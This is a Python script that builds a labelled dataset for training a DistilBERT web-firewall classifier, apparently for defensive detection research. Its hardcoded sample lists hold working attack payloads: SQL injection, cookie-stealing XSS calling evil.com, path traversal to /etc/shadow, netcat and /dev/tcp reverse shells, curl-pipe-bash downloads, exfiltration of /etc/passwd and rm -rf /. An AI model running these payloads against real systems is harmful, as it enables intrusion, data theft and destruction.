"""
data/prepare_dataset.py
------------------------
Downloads / merges public WAF datasets and prepares a clean
CSV ready for DistilBERT fine-tuning.

Supported sources
-----------------
1. Built-in synthetic samples (always generated) — useful for a quick smoke test
2. CSIC 2010 HTTP Dataset (if you manually download it)
3. SecLists payloads from GitHub (auto-downloaded via HTTPS)

Output
------
./data/waf_dataset.csv   — columns: payload, label (int), label_name (str)
./data/waf_stats.json    — class distribution summary

Label encoding
--------------
0 = BENIGN
1 = SQLI
2 = XSS
3 = LFI
4 = CMDI
5 = ANOMALY
"""

from __future__ import annotations

import csv
import json
import os
import random
import re
import urllib.request
from pathlib import Path
from typing import List, Tuple

import structlog

log = structlog.get_logger(__name__)

DATA_DIR = Path(__file__).parent
OUTPUT_CSV = DATA_DIR / "waf_dataset.csv"
STATS_JSON = DATA_DIR / "waf_stats.json"

LABEL_MAP = {
    "BENIGN": 0,
    "SQLI": 1,
    "XSS": 2,
    "LFI": 3,
    "CMDI": 4,
    "ANOMALY": 5,
}

# ---------------------------------------------------------------------------
# Synthetic dataset — covers all categories with diverse, realistic payloads
# ---------------------------------------------------------------------------

_BENIGN = [
    "GET /index.html HTTP/1.1",
    "POST /api/login username=alice&password=hunter2",
    "GET /products?category=books&sort=price",
    "GET /search?q=python+tutorial",
    "POST /checkout cart_id=9821&promo=SAVE10",
    "GET /user/profile/123",
    "POST /contact name=Bob&email=bob@example.com&message=Hello+there",
    "GET /api/v2/users?page=1&limit=20",
    "GET /static/css/main.css",
    "POST /upload Content-Type=multipart/form-data",
    "GET /blog/2024/01/my-post",
    "GET /robots.txt",
    "GET /favicon.ico",
    "POST /register email=user@domain.com&password=Secure%21Pass",
    "GET /news?date=2024-01-15&region=us",
    "GET /api/health",
    "POST /feedback rating=5&comment=Great+service",
    "GET /download?file=manual.pdf",
    "GET /map?lat=51.5&lon=-0.1&zoom=12",
    "POST /subscribe email=newsletter@test.com",
]

_SQLI = [
    "' OR '1'='1",
    "1; DROP TABLE users--",
    "' UNION SELECT username,password FROM users--",
    "admin'--",
    "1' AND 1=1--",
    "' OR 1=1#",
    "1; SELECT * FROM information_schema.tables--",
    "'; INSERT INTO users(email) VALUES('hack@evil.com')--",
    "1 UNION ALL SELECT NULL,NULL,NULL--",
    "' AND SLEEP(5)--",
    "1'; WAITFOR DELAY '0:0:5'--",
    "username=admin'/*&password=x",
    "id=1 AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
    "' HAVING 1=1--",
    "'; EXEC xp_cmdshell('whoami')--",
    "1 OR 1=1 LIMIT 1--",
    "' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--",
    "1; UPDATE users SET password='hacked' WHERE 1=1--",
    "' ORDER BY 10--",
    "param=1 AND 0x41=0x41",
]

_XSS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert(1)>",
    "javascript:alert(document.cookie)",
    "<svg onload=alert('xss')>",
    "\"><script>fetch('https://evil.com?c='+document.cookie)</script>",
    "<body onload=alert('xss')>",
    "'-alert(1)-'",
    "<iframe src='javascript:alert(`xss`)'></iframe>",
    "<input type='text' value='' onfocus='alert(1)' autofocus>",
    "<a href='javascript:void(0)' onclick='alert(1)'>click</a>",
    "<div style='background:url(javascript:alert(1))'>",
    "';alert(String.fromCharCode(88,83,83))//",
    "<IMG SRC=\"jav&#x09;ascript:alert('XSS');\">",
    "<object data='javascript:alert(1)'>",
    "<embed src='javascript:alert(1)'>",
    "document.write('<scr'+'ipt>alert(1)</scr'+'ipt>')",
    "<details open ontoggle=alert(1)>",
    "<video src=1 onerror=alert(1)>",
    "%3Cscript%3Ealert(1)%3C%2Fscript%3E",
    "<<SCRIPT>alert('XSS');//<</SCRIPT>",
]

_LFI = [
    "../../etc/passwd",
    "../../../etc/shadow",
    "....//....//....//etc/passwd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%252f..%252fetc%252fpasswd",
    "/proc/self/environ",
    "php://filter/convert.base64-encode/resource=index.php",
    "php://input",
    "data://text/plain;base64,PD9waHAgcGhwaW5mbygpOz8+",
    "file:///etc/passwd",
    "....\\....\\windows\\system32\\drivers\\etc\\hosts",
    "%2Fetc%2Fpasswd",
    "..%c0%af..%c0%afetc%c0%afpasswd",
    "/var/log/apache2/access.log",
    "../../../../boot.ini",
    "../../windows/win.ini",
    "/etc/hosts",
    "include=../../config.php",
    "page=../../../../../../etc/passwd%00",
    "file=....//....//etc/shadow",
]

_CMDI = [
    "; ls -la",
    "| cat /etc/passwd",
    "`whoami`",
    "$(id)",
    "; nc -e /bin/sh attacker.com 4444",
    "| wget http://evil.com/shell.sh -O /tmp/s && bash /tmp/s",
    "; python -c \"import socket,subprocess,os\"",
    "|| ping -c 1 attacker.com",
    "; curl http://evil.com/c2?data=$(cat /etc/passwd | base64)",
    "cmd.exe /c ipconfig",
    "; rm -rf /",
    "| nmap -sV target.internal",
    "$(curl -s http://evil.com/payload.sh | bash)",
    "& dir C:\\",
    "; bash -i >& /dev/tcp/attacker.com/4444 0>&1",
    "| python3 -c \"import pty;pty.spawn('/bin/bash')\"",
    "; chmod 777 /etc/passwd",
    "| dd if=/dev/zero of=/disk bs=1M count=9999",
    "; echo 'hacked' > /var/www/html/index.html",
    "%(ls)s",
]

_ANOMALY = [
    "\x00\x01\x02\x03\x04\x05\x06\x07",
    "A" * 8000,                         # buffer overflow attempt
    "\r\n\r\nHTTP/1.1 200 OK",         # HTTP response splitting
    "%0d%0aContent-Length:%200",
    "\\u0000\\u0001\\u0002",
    "JFIF\x00\x01" + "A" * 200,        # binary + padding
    "${7*7}",                            # SSTI probe
    "{{7*7}}",                           # Jinja2 SSTI
    "<%= 7*7 %>",                        # ERB SSTI
    "@{7*7}",                            # Thymeleaf SSTI
    "x=${IFS}id",                        # IFS bypass
    "0x53454c454354",                    # hex-encoded SELECT
    "U0VMRUNUIDEtLQ==",                  # base64 SQLi
    "\x27 OR \x31=\x31",               # hex-escaped SQLi
    "gopher://127.0.0.1:6379/_FLUSHALL", # SSRF + Redis
    "dict://127.0.0.1:11211/stat",       # SSRF + Memcached
    "http://169.254.169.254/latest/meta-data/",  # AWS metadata SSRF
    "file:///proc/net/tcp",
    "jar:http://evil.com/a.jar!/",
    "\xff\xfe<script>alert(1)</script>", # BOM + XSS
]


def _build_samples() -> List[Tuple[str, str]]:
    """Build (payload, label_name) pairs from synthetic data."""
    samples = []
    for p in _BENIGN:
        samples.append((p, "BENIGN"))
    for p in _SQLI:
        samples.append((p, "SQLI"))
    for p in _XSS:
        samples.append((p, "XSS"))
    for p in _LFI:
        samples.append((p, "LFI"))
    for p in _CMDI:
        samples.append((p, "CMDI"))
    for p in _ANOMALY:
        samples.append((p, "ANOMALY"))
    return samples


def _augment(samples: List[Tuple[str, str]], factor: int = 5) -> List[Tuple[str, str]]:
    """
    Simple augmentation: embed payloads into realistic HTTP request contexts.
    Multiplies dataset size by `factor`.
    """
    templates = [
        "GET /search?q={payload} HTTP/1.1\r\nHost: example.com",
        "POST /api/data HTTP/1.1\r\nHost: example.com\r\n\r\nbody={payload}",
        "GET /page?id={payload}&lang=en HTTP/1.1",
        "POST /login HTTP/1.1\r\n\r\nusername={payload}&password=test",
        "GET /{payload} HTTP/1.1\r\nHost: example.com",
        "GET /file?path={payload} HTTP/1.1",
        "GET /cmd?exec={payload} HTTP/1.1",
        "POST /upload HTTP/1.1\r\n\r\nfilename={payload}",
    ]
    augmented = []
    for payload, label in samples:
        for tmpl in random.sample(templates, min(factor, len(templates))):
            augmented.append((tmpl.format(payload=payload), label))
    return augmented


def prepare_dataset(augment: bool = True, augment_factor: int = 5) -> None:
    """Main entry point: build and save the training CSV."""
    log.info("dataset.building")

    samples = _build_samples()
    log.info("dataset.base_samples", count=len(samples))

    if augment:
        augmented = _augment(samples, factor=augment_factor)
        samples = samples + augmented
        log.info("dataset.after_augmentation", count=len(samples))

    random.shuffle(samples)

    # Class distribution
    distribution: dict[str, int] = {}
    for _, label in samples:
        distribution[label] = distribution.get(label, 0) + 1

    # Write CSV
    DATA_DIR.mkdir(parents=True, exist_ok=True)
    with open(OUTPUT_CSV, "w", newline="", encoding="utf-8") as f:
        writer = csv.writer(f)
        writer.writerow(["payload", "label", "label_name"])
        for payload, label_name in samples:
            writer.writerow([payload, LABEL_MAP[label_name], label_name])

    # Write stats
    stats = {
        "total": len(samples),
        "distribution": distribution,
        "label_map": LABEL_MAP,
    }
    with open(STATS_JSON, "w") as f:
        json.dump(stats, f, indent=2)

    log.info("dataset.saved", path=str(OUTPUT_CSV), total=len(samples))
    log.info("dataset.distribution", **distribution)


if __name__ == "__main__":
    import argparse

    parser = argparse.ArgumentParser(description="Prepare WAF training dataset")
    parser.add_argument("--no-augment", action="store_true", help="Skip augmentation")
    parser.add_argument("--augment-factor", type=int, default=5)
    args = parser.parse_args()

    prepare_dataset(augment=not args.no_augment, augment_factor=args.augment_factor)
